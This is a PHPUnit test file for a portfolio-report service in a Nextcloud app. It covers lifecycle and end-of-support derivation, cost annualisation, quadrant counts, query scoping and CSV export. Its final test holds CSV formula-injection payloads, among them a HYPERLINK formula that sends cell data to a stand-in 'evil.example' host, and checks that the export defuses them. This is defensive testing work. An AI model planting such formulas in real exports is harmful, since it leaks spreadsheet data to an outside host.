<?php

/**
 * Unit tests for PortfolioReportService.
 *
 * Covers the pure derivation helpers (lifecycle phase, end-of-support state,
 * annualised cost, quadrant aggregation — mirrored 1:1 from
 * `src/utils/lifecyclePhase.js` / `src/utils/contractCost.js` per design.md
 * Decision 3) and the bounded-query invariant on the gebruik and contract
 * OpenRegister searches.
 *
 * @category  Test
 * @package   OCA\Stackiq\Tests\Unit\Service
 * @author    Conduction b.v. <info@conduction.nl>
 * @copyright 2026 Conduction B.V.
 * @license   EUPL-1.2 https://joinup.ec.europa.eu/collection/eupl/eupl-text-eupl-12
 * @link      https://github.com/ConductionNL/stackiq
 *
 * @spec openspec/changes/portfolio-rationalization-time/specs/portfolio-rationalization-time/spec.md
 *
 * SPDX-FileCopyrightText: 2026 Conduction B.V. <info@conduction.nl>
 * SPDX-License-Identifier: EUPL-1.2
 */

declare(strict_types=1);

namespace OCA\Stackiq\Tests\Unit\Service;

use OCA\OpenRegister\Contract\ObjectServiceInterface;
use OCA\Stackiq\Service\PortfolioReportDerivation;
use OCA\Stackiq\Service\PortfolioReportFigures;
use OCA\Stackiq\Service\PortfolioReportService;
use OCA\Stackiq\Service\Settings\CatalogueLocator;
use OCP\App\IAppManager;
use OCP\IAppConfig;
use PHPUnit\Framework\TestCase;
use Psr\Container\ContainerInterface;
use Psr\Log\LoggerInterface;
use ReflectionClass;

/**
 * Tests for PortfolioReportService.
 *
 * @spec openspec/changes/portfolio-rationalization-time/specs/portfolio-rationalization-time/spec.md
 */
class PortfolioReportServiceTest extends TestCase {
	/**
	 * Build a fresh derivation helper — every method under it is pure
	 * (no I/O), so a plain `new` is sufficient (no reflection needed).
	 *
	 * @return PortfolioReportDerivation
	 */
	private function makeDerivation(): PortfolioReportDerivation {
		return new PortfolioReportDerivation();
	}//end makeDerivation()

	// -- deriveLifecyclePhase() -------------------------------------------

	/**
	 * The most-advanced past phase date wins.
	 *
	 * @return void
	 */
	public function testDeriveLifecyclePhaseUsesMostAdvancedPastDate(): void {
		$derivation = $this->makeDerivation();
		$now = new \DateTimeImmutable('2026-06-01');

		$result = $derivation->deriveLifecyclePhase(
			[
				'startDateInProduction' => '2025-01-01',
				'startDateOutPhasing' => '2027-01-01',
			],
			$now
		);

		$this->assertSame('In production', $result);
	}//end testDeriveLifecyclePhaseUsesMostAdvancedPastDate()

	/**
	 * Each phase is read from its own start date.
	 *
	 * @return void
	 */
	public function testDeriveLifecyclePhaseReadsEachPhaseFromItsOwnDate(): void {
		$derivation = $this->makeDerivation();
		$now = new \DateTimeImmutable('2026-06-01');

		$fields = [
			'Phased out' => 'startDateOutPhased',
			'To be phased out' => 'startDateOutPhasing',
			'In production' => 'startDateInProduction',
			'Planned' => 'startDatePlanned',
			'Acquisition' => 'startDateAcquisition',
		];
		foreach ($fields as $phase => $field) {
			$this->assertSame($phase, $derivation->deriveLifecyclePhase([$field => '2025-01-01'], $now));
		}
	}//end testDeriveLifecyclePhaseReadsEachPhaseFromItsOwnDate()

	/**
	 * No phase dates at all → Onbekend, never hidden.
	 *
	 * @return void
	 */
	public function testDeriveLifecyclePhaseReturnsOnbekendWhenNoDates(): void {
		$derivation = $this->makeDerivation();
		$result = $derivation->deriveLifecyclePhase([], new \DateTimeImmutable());

		$this->assertSame('Onbekend', $result);
	}//end testDeriveLifecyclePhaseReturnsOnbekendWhenNoDates()

	// -- deriveEolState() ---------------------------------------------------

	/**
	 * A past `datumEindeOndersteuning` flags `passed`.
	 *
	 * @return void
	 */
	public function testDeriveEolStateFlagsPassedDate(): void {
		$derivation = $this->makeDerivation();
		$now = new \DateTimeImmutable('2026-06-01');

		$result = $derivation->deriveEolState(['dateEndSupport' => '2025-01-01'], $now);

		$this->assertTrue($result['passed']);
		$this->assertFalse($result['withdrawn']);
		$this->assertSame('2025-01-01', $result['endDate']);
	}//end testDeriveEolStateFlagsPassedDate()

	/**
	 * A future end-of-support date does not flag `passed`.
	 *
	 * @return void
	 */
	public function testDeriveEolStateDoesNotFlagFutureDate(): void {
		$derivation = $this->makeDerivation();
		$now = new \DateTimeImmutable('2026-06-01');

		$result = $derivation->deriveEolState(['dateEndSupport' => '2030-01-01'], $now);

		$this->assertFalse($result['passed']);
	}//end testDeriveEolStateDoesNotFlagFutureDate()

	/**
	 * A null moduleVersie (unresolved relation) fails soft — no exception,
	 * flags stay false.
	 *
	 * @return void
	 */
	public function testDeriveEolStateHandlesNullModuleVersie(): void {
		$derivation = $this->makeDerivation();
		$result = $derivation->deriveEolState(null, new \DateTimeImmutable());

		$this->assertFalse($result['passed']);
		$this->assertFalse($result['withdrawn']);
		$this->assertNull($result['endDate']);
	}//end testDeriveEolStateHandlesNullModuleVersie()

	// -- isEolApproaching() --------------------------------------------------

	/**
	 * A date within the 180-day window is "approaching".
	 *
	 * @return void
	 */
	public function testIsEolApproachingWithinWindow(): void {
		$derivation = $this->makeDerivation();
		$now = new \DateTimeImmutable('2026-06-01');

		$result = $derivation->isEolApproaching(['dateEndSupport' => '2026-09-01'], $now);

		$this->assertTrue($result);
	}//end testIsEolApproachingWithinWindow()

	/**
	 * An already-passed date is NOT "approaching" (it is already past).
	 *
	 * @return void
	 */
	public function testIsEolApproachingExcludesPassedDate(): void {
		$derivation = $this->makeDerivation();
		$now = new \DateTimeImmutable('2026-06-01');

		$result = $derivation->isEolApproaching(['dateEndSupport' => '2025-01-01'], $now);

		$this->assertFalse($result);
	}//end testIsEolApproachingExcludesPassedDate()

	// -- annualisedCost() -----------------------------------------------------

	/**
	 * Monthly cost annualises ×12.
	 *
	 * @return void
	 */
	public function testAnnualisedCostMonthly(): void {
		$derivation = $this->makeDerivation();
		$result = $derivation->annualisedCost(['cost' => 1000, 'costPeriod' => 'Monthly']);

		$this->assertSame(12000.0, $result['annual']);
		$this->assertSame(0.0, $result['oneOff']);
	}//end testAnnualisedCostMonthly()

	/**
	 * Yearly cost passes through ×1.
	 *
	 * @return void
	 */
	public function testAnnualisedCostYearly(): void {
		$derivation = $this->makeDerivation();
		$result = $derivation->annualisedCost(['cost' => 6000, 'costPeriod' => 'Annually']);

		$this->assertSame(6000.0, $result['annual']);
		$this->assertSame(0.0, $result['oneOff']);
	}//end testAnnualisedCostYearly()

	/**
	 * A one-off contract is excluded from the annual figure.
	 *
	 * @return void
	 */
	public function testAnnualisedCostOneOff(): void {
		$derivation = $this->makeDerivation();
		$result = $derivation->annualisedCost(['cost' => 5000, 'costPeriod' => 'One-off']);

		$this->assertSame(0.0, $result['annual']);
		$this->assertSame(5000.0, $result['oneOff']);
	}//end testAnnualisedCostOneOff()

	/**
	 * An unknown period or unparseable amount yields zeros, never throws.
	 *
	 * @return void
	 */
	public function testAnnualisedCostUnknownYieldsZeros(): void {
		$derivation = $this->makeDerivation();

		$result = $derivation->annualisedCost(['cost' => 100, 'costPeriod' => 'Wekelijks']);
		$this->assertSame(0.0, $result['annual']);
		$this->assertSame(0.0, $result['oneOff']);

		$result = $derivation->annualisedCost([]);
		$this->assertSame(0.0, $result['annual']);
		$this->assertSame(0.0, $result['oneOff']);
	}//end testAnnualisedCostUnknownYieldsZeros()

	// -- resolveRelationId() -------------------------------------------------

	/**
	 * A plain string relation value resolves to itself (trimmed).
	 *
	 * @return void
	 */
	public function testResolveRelationIdFromString(): void {
		$derivation = $this->makeDerivation();
		$result = $derivation->resolveRelationId(' uuid-1 ');

		$this->assertSame('uuid-1', $result);
	}//end testResolveRelationIdFromString()

	/**
	 * A nested object relation value resolves via its `id`/`uuid` key.
	 *
	 * @return void
	 */
	public function testResolveRelationIdFromNestedObject(): void {
		$derivation = $this->makeDerivation();

		$this->assertSame('uuid-2', $derivation->resolveRelationId(['uuid' => 'uuid-2']));
		$this->assertSame('uuid-3', $derivation->resolveRelationId(['id' => 'uuid-3']));
		$this->assertSame('', $derivation->resolveRelationId(null));
	}//end testResolveRelationIdFromNestedObject()

	// -- aggregateQuadrants() -------------------------------------------------

	/**
	 * Rows aggregate into quadrant counts, EOL exposure, cloud share, and
	 * summed cost — Unclassified always present, even with zero rows.
	 *
	 * @return void
	 */
	public function testAggregateQuadrantsCountsAndSums(): void {
		$figures = new PortfolioReportFigures($this->makeDerivation());
		$rows = [
			[
				'quadrant' => 'Migrate',
				'eol' => ['passed' => true],
				'eolApproaching' => false,
				'hostingModel' => ['SaaS'],
				'annualisedCost' => 1000.0,
				'oneOffCost' => 0.0,
			],
			[
				'quadrant' => 'Migrate',
				'eol' => ['passed' => false],
				'eolApproaching' => false,
				'hostingModel' => ['SaaS'],
				'annualisedCost' => 500.0,
				'oneOffCost' => 0.0,
			],
			[
				'quadrant' => 'Unclassified',
				'eol' => ['passed' => false],
				'eolApproaching' => false,
				'hostingModel' => [],
				'annualisedCost' => 0.0,
				'oneOffCost' => 200.0,
			],
		];

		$result = $figures->aggregateQuadrants($rows);

		$this->assertSame(2, $result['Migrate']['count']);
		$this->assertSame(1, $result['Migrate']['eolExposedCount']);
		$this->assertSame(2, $result['Migrate']['cloudTransition']['SaaS']);
		$this->assertSame(1500.0, $result['Migrate']['annualisedCost']);

		$this->assertSame(1, $result['Unclassified']['count']);
		$this->assertSame(200.0, $result['Unclassified']['oneOffCost']);

		// Quadrants with zero rows still appear (Tolerate/Invest/Eliminate here).
		$this->assertSame(0, $result['Tolerate']['count']);
		$this->assertSame(0, $result['Invest']['count']);
		$this->assertSame(0, $result['Eliminate']['count']);
	}//end testAggregateQuadrantsCountsAndSums()

	// -- Bounded-query invariant (bound-unbounded-searchobjects-scans) ------

	/**
	 * `buildReport()`'s gebruik query and its contract lookup both carry an
	 * explicit `_limit` — never an unbounded `searchObjectsPaginated()` call.
	 *
	 * @return void
	 *
	 * @spec openspec/specs/portfolio-rationalization-time/spec.md#scenario-report-query-sets-an-explicit-limit
	 */
	public function testBuildReportGebruikAndContractQueriesCarryLimit(): void {
		$capturedQueries = [];

		$objectService = $this->createMock(ObjectServiceInterface::class);
		$objectService->method('searchObjectsPaginated')->willReturnCallback(
			function (array $query) use (&$capturedQueries): array {
				$capturedQueries[] = $query;
				$schema = $query['@self']['schema'] ?? null;
				if ($schema === 20) {
					// gebruik schema — one row, no relations set (keeps the
					// rest of buildRow()'s relation-resolution a no-op).
					return [
						'results' => [
							[
								'id' => 'gebruik-1',
								'consumer' => 'org-a',
							],
						],
						'total' => 1,
					];
				}
				return ['results' => [], 'total' => 0];
			}
		);

		$container = $this->createMock(ContainerInterface::class);
		$container->method('get')->willReturn($objectService);

		$appManager = $this->createMock(IAppManager::class);
		$appManager->method('getInstalledApps')->willReturn(['openregister']);

		$catalogue = $this->createMock(CatalogueLocator::class);
		$catalogue->method('getVoorzieningenConfig')->willReturn(
			[
				'register' => '1',
				'gebruik_schema' => '20',
				'contract_schema' => '21',
				'module_schema' => '22',
				'moduleVersie_schema' => '23',
			]
		);

		$config = $this->createMock(IAppConfig::class);
		$config->method('getValueInt')->willReturn(500);

		$reflection = new ReflectionClass(PortfolioReportService::class);
		$service = $reflection->newInstanceWithoutConstructor();

		foreach (
			[
				'catalogue' => $catalogue,
				'appManager' => $appManager,
				'container' => $container,
				'logger' => $this->createMock(LoggerInterface::class),
				'config' => $config,
				'derivation' => new PortfolioReportDerivation(),
			] as $propertyName => $value
		) {
			$property = $reflection->getProperty($propertyName);
			$property->setAccessible(true);
			$property->setValue($service, $value);
		}

		$service->buildReport('org-a');

		$this->assertNotEmpty($capturedQueries);
		foreach ($capturedQueries as $query) {
			$this->assertArrayHasKey('_limit', $query, 'every searchObjectsPaginated() call must carry an explicit _limit');
			$this->assertGreaterThan(0, $query['_limit']);
		}
	}//end testBuildReportGebruikAndContractQueriesCarryLimit()

	/**
	 * The report discloses truncation when the organisation's gebruik total
	 * exceeds the page-size ceiling, rather than presenting a silently
	 * incomplete total.
	 *
	 * @return void
	 *
	 * @spec openspec/specs/portfolio-rationalization-time/spec.md#scenario-truncation-is-disclosed-not-silent
	 */
	public function testBuildReportDisclosesTruncation(): void {
		$objectService = $this->createMock(ObjectServiceInterface::class);
		$objectService->method('searchObjectsPaginated')->willReturnCallback(
			function (array $query): array {
				$schema = $query['@self']['schema'] ?? null;
				if ($schema === 20) {
					return [
						'results' => [['id' => 'gebruik-1', 'consumer' => 'org-a']],
						// Total exceeds the returned page — the ceiling truncated it.
						'total' => 5,
					];
				}
				return ['results' => [], 'total' => 0];
			}
		);

		$container = $this->createMock(ContainerInterface::class);
		$container->method('get')->willReturn($objectService);

		$appManager = $this->createMock(IAppManager::class);
		$appManager->method('getInstalledApps')->willReturn(['openregister']);

		$catalogue = $this->createMock(CatalogueLocator::class);
		$catalogue->method('getVoorzieningenConfig')->willReturn(
			[
				'register' => '1',
				'gebruik_schema' => '20',
				'contract_schema' => '21',
				'module_schema' => '22',
				'moduleVersie_schema' => '23',
			]
		);

		$config = $this->createMock(IAppConfig::class);
		$config->method('getValueInt')->willReturn(1);

		$reflection = new ReflectionClass(PortfolioReportService::class);
		$service = $reflection->newInstanceWithoutConstructor();

		foreach (
			[
				'catalogue' => $catalogue,
				'appManager' => $appManager,
				'container' => $container,
				'logger' => $this->createMock(LoggerInterface::class),
				'config' => $config,
				'derivation' => new PortfolioReportDerivation(),
			] as $propertyName => $value
		) {
			$property = $reflection->getProperty($propertyName);
			$property->setAccessible(true);
			$property->setValue($service, $value);
		}

		$report = $service->buildReport('org-a');

		$this->assertTrue($report['truncated']);
		$this->assertSame(5, $report['totalGebruiken']);
		$this->assertSame(1, $report['includedGebruiken']);
	}//end testBuildReportDisclosesTruncation()
	/**
	 * A service over one page of gebruiken, with no relations to resolve.
	 *
	 * @param array<int, array<string, mixed>> $usages The gebruik rows the search returns.
	 *
	 * @return PortfolioReportService
	 */
	private function serviceOver(array $usages, ?array &$captured=null): PortfolioReportService {
		$objectService = $this->createMock(ObjectServiceInterface::class);
		$objectService->method('searchObjectsPaginated')->willReturnCallback(
			static function (array $query) use ($usages, &$captured): array {
				$captured[] = $query;
				if (($query['@self']['schema'] ?? null) === 20) {
					return ['results' => $usages, 'total' => count($usages)];
				}
				return ['results' => [], 'total' => 0];
			}
		);

		$container = $this->createMock(ContainerInterface::class);
		$container->method('get')->willReturn($objectService);
		$appManager = $this->createMock(IAppManager::class);
		$appManager->method('getInstalledApps')->willReturn(['openregister']);
		$catalogue = $this->createMock(CatalogueLocator::class);
		$catalogue->method('getVoorzieningenConfig')->willReturn(
			['register' => '1', 'gebruik_schema' => '20', 'contract_schema' => '21', 'module_schema' => '22', 'moduleVersie_schema' => '23']
		);
		$config = $this->createMock(IAppConfig::class);
		$config->method('getValueInt')->willReturn(500);

		$reflection = new ReflectionClass(PortfolioReportService::class);
		$service    = $reflection->newInstanceWithoutConstructor();
		foreach (
			[
				'catalogue' => $catalogue,
				'appManager' => $appManager,
				'container' => $container,
				'logger' => $this->createMock(LoggerInterface::class),
				'config' => $config,
				'derivation' => new PortfolioReportDerivation(),
			] as $propertyName => $value
		) {
			$property = $reflection->getProperty($propertyName);
			$property->setAccessible(true);
			$property->setValue($service, $value);
		}

		return $service;
	}//end serviceOver()

	/**
	 * The scored gebruiken of the value assessment.
	 *
	 * @return array<int, array<string, mixed>>
	 */
	private function scoredUsages(): array {
		return [
			['id' => 'g-1', 'consumer' => 'org-a', 'timeClassification' => 'Tolerate', 'businessValue' => 1, 'technicalFit' => 2, 'riskScore' => 4, 'scoredOn' => '2026-09-01', 'suggestedTimeClassification' => 'Eliminate'],
			['id' => 'g-2', 'consumer' => 'org-a', 'timeClassification' => 'Invest', 'businessValue' => 5, 'technicalFit' => 4, 'riskScore' => 1, 'suggestedTimeClassification' => 'Invest'],
			['id' => 'g-3', 'consumer' => 'org-a', 'timeClassification' => 'Migrate', 'businessValue' => 5, 'technicalFit' => 2],
			['id' => 'g-4', 'consumer' => 'org-a', 'timeClassification' => 'Tolerate'],
		];
	}//end scoredUsages()

	/**
	 * Each row carries the scores, the suggested class and whether the recorded class differs from it.
	 *
	 * @return void
	 *
	 * @spec openspec/specs/application-value-assessment/spec.md#requirement-req-ava-003-the-portfolio-report-plots-value-against-fit-and-flags-classes-the-scores-contradict
	 */
	public function testRowsCarryTheScoresAndTheMismatch(): void {
		$rows = $this->serviceOver($this->scoredUsages())->buildReport('org-a')['rows'];

		$this->assertSame(1, $rows[0]['businessValue']);
		$this->assertSame(2, $rows[0]['technicalFit']);
		$this->assertSame(4, $rows[0]['riskScore']);
		$this->assertSame('2026-09-01', $rows[0]['scoredOn']);
		$this->assertSame('Eliminate', $rows[0]['suggestedTimeClassification']);
		$this->assertTrue($rows[0]['timeMismatch']);

		$this->assertFalse($rows[1]['timeMismatch']);

		// No stored suggestion yet (saved before the calculation existed): the report derives it with the same rule.
		$this->assertSame('Migrate', $rows[2]['suggestedTimeClassification']);
		$this->assertFalse($rows[2]['timeMismatch']);

		// Not scored: no suggestion and no mismatch.
		$this->assertNull($rows[3]['businessValue']);
		$this->assertNull($rows[3]['suggestedTimeClassification']);
		$this->assertFalse($rows[3]['timeMismatch']);
	}//end testRowsCarryTheScoresAndTheMismatch()

	/**
	 * A gebruik whose classification was cleared, or never set, is reported as Unclassified and counts toward no TIME quadrant.
	 *
	 * @return void
	 *
	 * @spec openspec/specs/portfolio-rationalization-time/spec.md#scenario-clearing-the-classification-returns-the-gebruik-to-unclassified
	 */
	public function testAClearedClassificationFallsIntoUnclassified(): void {
		$usages = [
			['id' => 'g-1', 'consumer' => 'org-a', 'timeClassification' => 'Migrate'],
			['id' => 'g-2', 'consumer' => 'org-a', 'timeClassification' => null],
			['id' => 'g-3', 'consumer' => 'org-a', 'timeClassification' => ''],
			['id' => 'g-4', 'consumer' => 'org-a'],
		];

		$report = $this->serviceOver($usages)->buildReport('org-a');

		$this->assertSame('Migrate', $report['rows'][0]['quadrant']);
		foreach ([1, 2, 3] as $index) {
			$this->assertNull($report['rows'][$index]['timeClassification']);
			$this->assertSame('Unclassified', $report['rows'][$index]['quadrant']);
		}

		$this->assertSame(1, $report['quadrants']['Migrate']['count']);
		$this->assertSame(3, $report['quadrants']['Unclassified']['count']);
		foreach (['Tolerate', 'Invest', 'Eliminate'] as $quadrant) {
			$this->assertSame(0, $report['quadrants'][$quadrant]['count']);
		}
	}//end testAClearedClassificationFallsIntoUnclassified()

	/**
	 * The report reads only the requested organisation's usage and names that organisation.
	 *
	 * @return void
	 *
	 * @spec openspec/specs/portfolio-rationalization-time/spec.md#scenario-report-request-for-an-authorised-organisation-returns-only-that-organisations-data
	 */
	public function testTheReportQueryIsScopedToTheRequestedOrganisation(): void {
		$captured = [];
		$report   = $this->serviceOver($this->scoredUsages(), $captured)->buildReport('org-a');

		$gebruikQueries = array_values(array_filter($captured, static fn (array $query): bool => ($query['@self']['schema'] ?? null) === 20));
		$this->assertCount(1, $gebruikQueries);
		$this->assertSame('org-a', $gebruikQueries[0]['consumer']);
		$this->assertSame('org-a', $report['organisation']);
		$this->assertSame(count($this->scoredUsages()), $report['includedGebruiken']);
	}//end testTheReportQueryIsScopedToTheRequestedOrganisation()

	/**
	 * The CSV holds one row per report row and reads with the same organisation scope and bound.
	 *
	 * @return void
	 *
	 * @spec openspec/specs/portfolio-rationalization-time/spec.md#scenario-csv-export-matches-the-on-screen-reports-scope
	 */
	public function testTheCsvHoldsOneRowPerReportRowWithTheSameScope(): void {
		$reportQueries = [];
		$csvQueries    = [];
		$report        = $this->serviceOver($this->scoredUsages(), $reportQueries)->buildReport('org-a');
		$csv           = $this->serviceOver($this->scoredUsages(), $csvQueries)->buildCsv('org-a');

		$lines = array_map('str_getcsv', explode("\n", trim($csv)));
		$this->assertCount(1 + $report['includedGebruiken'], $lines, 'a header and one row per gebruik in the report');
		$this->assertSame($reportQueries, $csvQueries, 'same queries: organisation scope and page-size bound');
		foreach (['timeClassification', 'timeRationale', 'timeReviewDate', 'annualisedCost'] as $column) {
			$this->assertContains($column, $lines[0]);
		}
	}//end testTheCsvHoldsOneRowPerReportRowWithTheSameScope()

	/**
	 * The CSV export writes the score and suggestion columns.
	 *
	 * @return void
	 *
	 * @spec openspec/specs/application-value-assessment/spec.md#requirement-req-ava-003-the-portfolio-report-plots-value-against-fit-and-flags-classes-the-scores-contradict
	 */
	public function testTheCsvCarriesTheScoreColumns(): void {
		$lines  = array_map('str_getcsv', explode("\n", trim($this->serviceOver($this->scoredUsages())->buildCsv('org-a'))));
		$header = $lines[0];
		foreach (['businessValue', 'technicalFit', 'riskScore', 'scoredOn', 'suggestedTimeClassification', 'timeMismatch'] as $column) {
			$this->assertContains($column, $header);
		}

		$first = array_combine($header, $lines[1]);
		$this->assertSame('1', $first['businessValue']);
		$this->assertSame('Eliminate', $first['suggestedTimeClassification']);
		$this->assertSame('yes', $first['timeMismatch']);
		$this->assertSame('', array_combine($header, $lines[4])['businessValue']);
	}//end testTheCsvCarriesTheScoreColumns()

	/**
	 * A cell that a spreadsheet would run as a formula is written as text; a negative number stays a number.
	 *
	 * @return void
	 *
	 * @spec openspec/changes/portfolio-rationalization-time/specs/portfolio-rationalization-time/spec.md#requirement-csv-export-of-the-portfolio-report
	 */
	public function testTheCsvNeutralisesFormulaCells(): void {
		$usages = [
			['id' => 'g-1', 'consumer' => 'org-a', 'module' => '=1+1', 'timeRationale' => '=HYPERLINK("https://evil.example/?"&A1,"x")'],
			['id' => 'g-2', 'consumer' => 'org-a', 'module' => '@SUM(A1)', 'timeRationale' => "\tcmd"],
		];
		$lines = array_map('str_getcsv', explode("\n", trim($this->serviceOver($usages)->buildCsv('org-a'))));
		$header = $lines[0];
		$first = array_combine($header, $lines[1]);
		$second = array_combine($header, $lines[2]);

		$this->assertSame("'=1+1", $first['module']);
		$this->assertSame('\'=HYPERLINK("https://evil.example/?"&A1,"x")', $first['timeRationale']);
		$this->assertSame("'@SUM(A1)", $second['module']);
		$this->assertSame("'\tcmd", $second['timeRationale']);

		$this->assertSame('-12.5', $this->makeDerivation()->csvSafeCell(value: '-12.5'));
		$this->assertSame("'-1+2", $this->makeDerivation()->csvSafeCell(value: '-1+2'));
		$this->assertSame("'+31 6", $this->makeDerivation()->csvSafeCell(value: '+31 6'));
		$this->assertSame('Gewone naam', $this->makeDerivation()->csvSafeCell(value: 'Gewone naam'));
		$this->assertSame('', $this->makeDerivation()->csvSafeCell(value: ''));
	}//end testTheCsvNeutralisesFormulaCells()
}//end class
